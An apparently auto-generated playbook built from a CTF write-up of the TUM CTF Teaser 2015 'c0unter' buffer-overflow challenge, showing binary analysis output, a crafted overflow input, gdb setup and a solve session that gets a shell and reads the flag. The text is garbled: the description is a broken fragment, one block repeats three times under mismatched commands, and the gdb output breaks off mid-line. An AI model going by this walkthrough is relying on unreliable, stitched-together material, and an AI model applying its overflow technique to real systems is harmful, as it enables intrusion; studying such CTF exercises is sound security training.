# TUM CTF Teaser 2015: c0unter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3A7B57625EB397E`
> Repository: ctfs/write-ups-2015
> Original path: tum-ctf-teaser-2015/pwn/c0unter/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/tum-ctf-teaser-2015/pwn/c0unter/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Tum CTF Teaser 2015
**Difficulty:** 

## Description

by polym This writeup is based on following writeups:

## Concept

by polym This writeup is based on following writeups:

## Objective

Reproduce the documented solution for TUM CTF Teaser 2015: c0unter and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Meta
- Meta (command 2)
- Meta (command 3)

## Tools

netcat, python, gdb, checksec, file, radare2

## Phases

### analysis: Meta

Keywords: Stack Buffer Overflow (sbo) (Somewhat) Hidden function execl We are given a x86-64bit stripped ELF for Linux: Running checksec in gdb-peda: Only NX is enabled, forbidding us from executing crafted shellcode on the stack Running it: Echos back your input (hello) in a randomized order Decompiling it with radare2 (r2 -A ./counter): [0x004005e0]> VV @ main: Main just calls fcn.00400720, lets jump to this offset with o 0x00400720 to see this (press p once again to also see all offsets): fcn

```bash
file counter
counter: ELF 64-bit LSB  executable, x86-64, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.32, BuildID[sha1]=b065123973be4586a6b10f277cda428776bde80b, stripped
```

**Expected:** [0x004005e0]> ii # show imported and used functions
[Imports]
ordinal=001 plt=0x00400550 bind=GLOBAL type=FUNC name=free
ordinal=002 plt=0x00400560 bind=GLOBAL type=FUNC name=__isoc99_fscanf
ordinal=003 plt=0x00400570 bind=GLOBAL type=FUNC name=puts
ordinal=004 plt=0x00400580 bind=GLOBAL type=FUNC name=__libc_start_main
ordinal=005 plt=0x00400590 bind=UNKNOWN type=NOTYPE name=__gmon_start__
ordinal=006 plt=0x004005a0 bind=GLOBAL type=FUNC name=malloc
ordinal=007 plt=0x004005b0 bind=GLOBAL type=FUNC name=exit
ordinal=008 plt=0x004005c0 bind=GLOBAL type=FUNC name=execl

8 imports
...
$ p solve.py 
[+] Opening connection to localhost on port 6666: Done
[*] Switching to interactive mode

$ $ ls -l
total 12
-rwxrw-r-- 1 vbox vbox 5384 Jan 24 09:41 counter
-rw-rw-r-- 1 vbox vbox   32 Jan 24 11:53 flag.txt
$ $ cat flag.txt
<REDACTED_FLAG>
$ $ exit
[*] Got EOF while reading in interactive
$ ^D
[*] Closed connection to localhost port 6666
...
$ p -c 'print "\x98"*7+"\x99"' > in
$ xxd in 
0000000: 9898 9898 9898 9899 0a                   .........
$ gdb ./counter 
Reading symbols from ./counter...(no debugging symbols found)...done.
gdb-peda$ b *0x4007b0
Breakpoint 1 at 0x400

### analysis: Meta (command 2)

Keywords: Stack Buffer Overflow (sbo) (Somewhat) Hidden function execl We are given a x86-64bit stripped ELF for Linux: Running checksec in gdb-peda: Only NX is enabled, forbidding us from executing crafted shellcode on the stack Running it: Echos back your input (hello) in a randomized order Decompiling it with radare2 (r2 -A ./counter): [0x004005e0]> VV @ main: Main just calls fcn.00400720, lets jump to this offset with o 0x00400720 to see this (press p once again to also see all offsets): fcn

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : ENABLED
PIE       : disabled
RELRO     : disabled
```

**Expected:** [0x004005e0]> ii # show imported and used functions
[Imports]
ordinal=001 plt=0x00400550 bind=GLOBAL type=FUNC name=free
ordinal=002 plt=0x00400560 bind=GLOBAL type=FUNC name=__isoc99_fscanf
ordinal=003 plt=0x00400570 bind=GLOBAL type=FUNC name=puts
ordinal=004 plt=0x00400580 bind=GLOBAL type=FUNC name=__libc_start_main
ordinal=005 plt=0x00400590 bind=UNKNOWN type=NOTYPE name=__gmon_start__
ordinal=006 plt=0x004005a0 bind=GLOBAL type=FUNC name=malloc
ordinal=007 plt=0x004005b0 bind=GLOBAL type=FUNC name=exit
ordinal=008 plt=0x004005c0 bind=GLOBAL type=FUNC name=execl

8 imports
...
$ p solve.py 
[+] Opening connection to localhost on port 6666: Done
[*] Switching to interactive mode

$ $ ls -l
total 12
-rwxrw-r-- 1 vbox vbox 5384 Jan 24 09:41 counter
-rw-rw-r-- 1 vbox vbox   32 Jan 24 11:53 flag.txt
$ $ cat flag.txt
<REDACTED_FLAG>
$ $ exit
[*] Got EOF while reading in interactive
$ ^D
[*] Closed connection to localhost port 6666
...
$ p -c 'print "\x98"*7+"\x99"' > in
$ xxd in 
0000000: 9898 9898 9898 9899 0a                   .........
$ gdb ./counter 
Reading symbols from ./counter...(no debugging symbols found)...done.
gdb-peda$ b *0x4007b0
Breakpoint 1 at 0x400

### analysis: Meta (command 3)

Keywords: Stack Buffer Overflow (sbo) (Somewhat) Hidden function execl We are given a x86-64bit stripped ELF for Linux: Running checksec in gdb-peda: Only NX is enabled, forbidding us from executing crafted shellcode on the stack Running it: Echos back your input (hello) in a randomized order Decompiling it with radare2 (r2 -A ./counter): [0x004005e0]> VV @ main: Main just calls fcn.00400720, lets jump to this offset with o 0x00400720 to see this (press p once again to also see all offsets): fcn

```bash
./counter
hello
ehllo
```

**Expected:** [0x004005e0]> ii # show imported and used functions
[Imports]
ordinal=001 plt=0x00400550 bind=GLOBAL type=FUNC name=free
ordinal=002 plt=0x00400560 bind=GLOBAL type=FUNC name=__isoc99_fscanf
ordinal=003 plt=0x00400570 bind=GLOBAL type=FUNC name=puts
ordinal=004 plt=0x00400580 bind=GLOBAL type=FUNC name=__libc_start_main
ordinal=005 plt=0x00400590 bind=UNKNOWN type=NOTYPE name=__gmon_start__
ordinal=006 plt=0x004005a0 bind=GLOBAL type=FUNC name=malloc
ordinal=007 plt=0x004005b0 bind=GLOBAL type=FUNC name=exit
ordinal=008 plt=0x004005c0 bind=GLOBAL type=FUNC name=execl

8 imports
...
$ p solve.py 
[+] Opening connection to localhost on port 6666: Done
[*] Switching to interactive mode

$ $ ls -l
total 12
-rwxrw-r-- 1 vbox vbox 5384 Jan 24 09:41 counter
-rw-rw-r-- 1 vbox vbox   32 Jan 24 11:53 flag.txt
$ $ cat flag.txt
<REDACTED_FLAG>
$ $ exit
[*] Got EOF while reading in interactive
$ ^D
[*] Closed connection to localhost port 6666
...
$ p -c 'print "\x98"*7+"\x99"' > in
$ xxd in 
0000000: 9898 9898 9898 9899 0a                   .........
$ gdb ./counter 
Reading symbols from ./counter...(no debugging symbols found)...done.
gdb-peda$ b *0x4007b0
Breakpoint 1 at 0x400

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `tum-ctf-teaser-2015/pwn/c0unter/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/tum-ctf-teaser-2015/pwn/c0unter/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
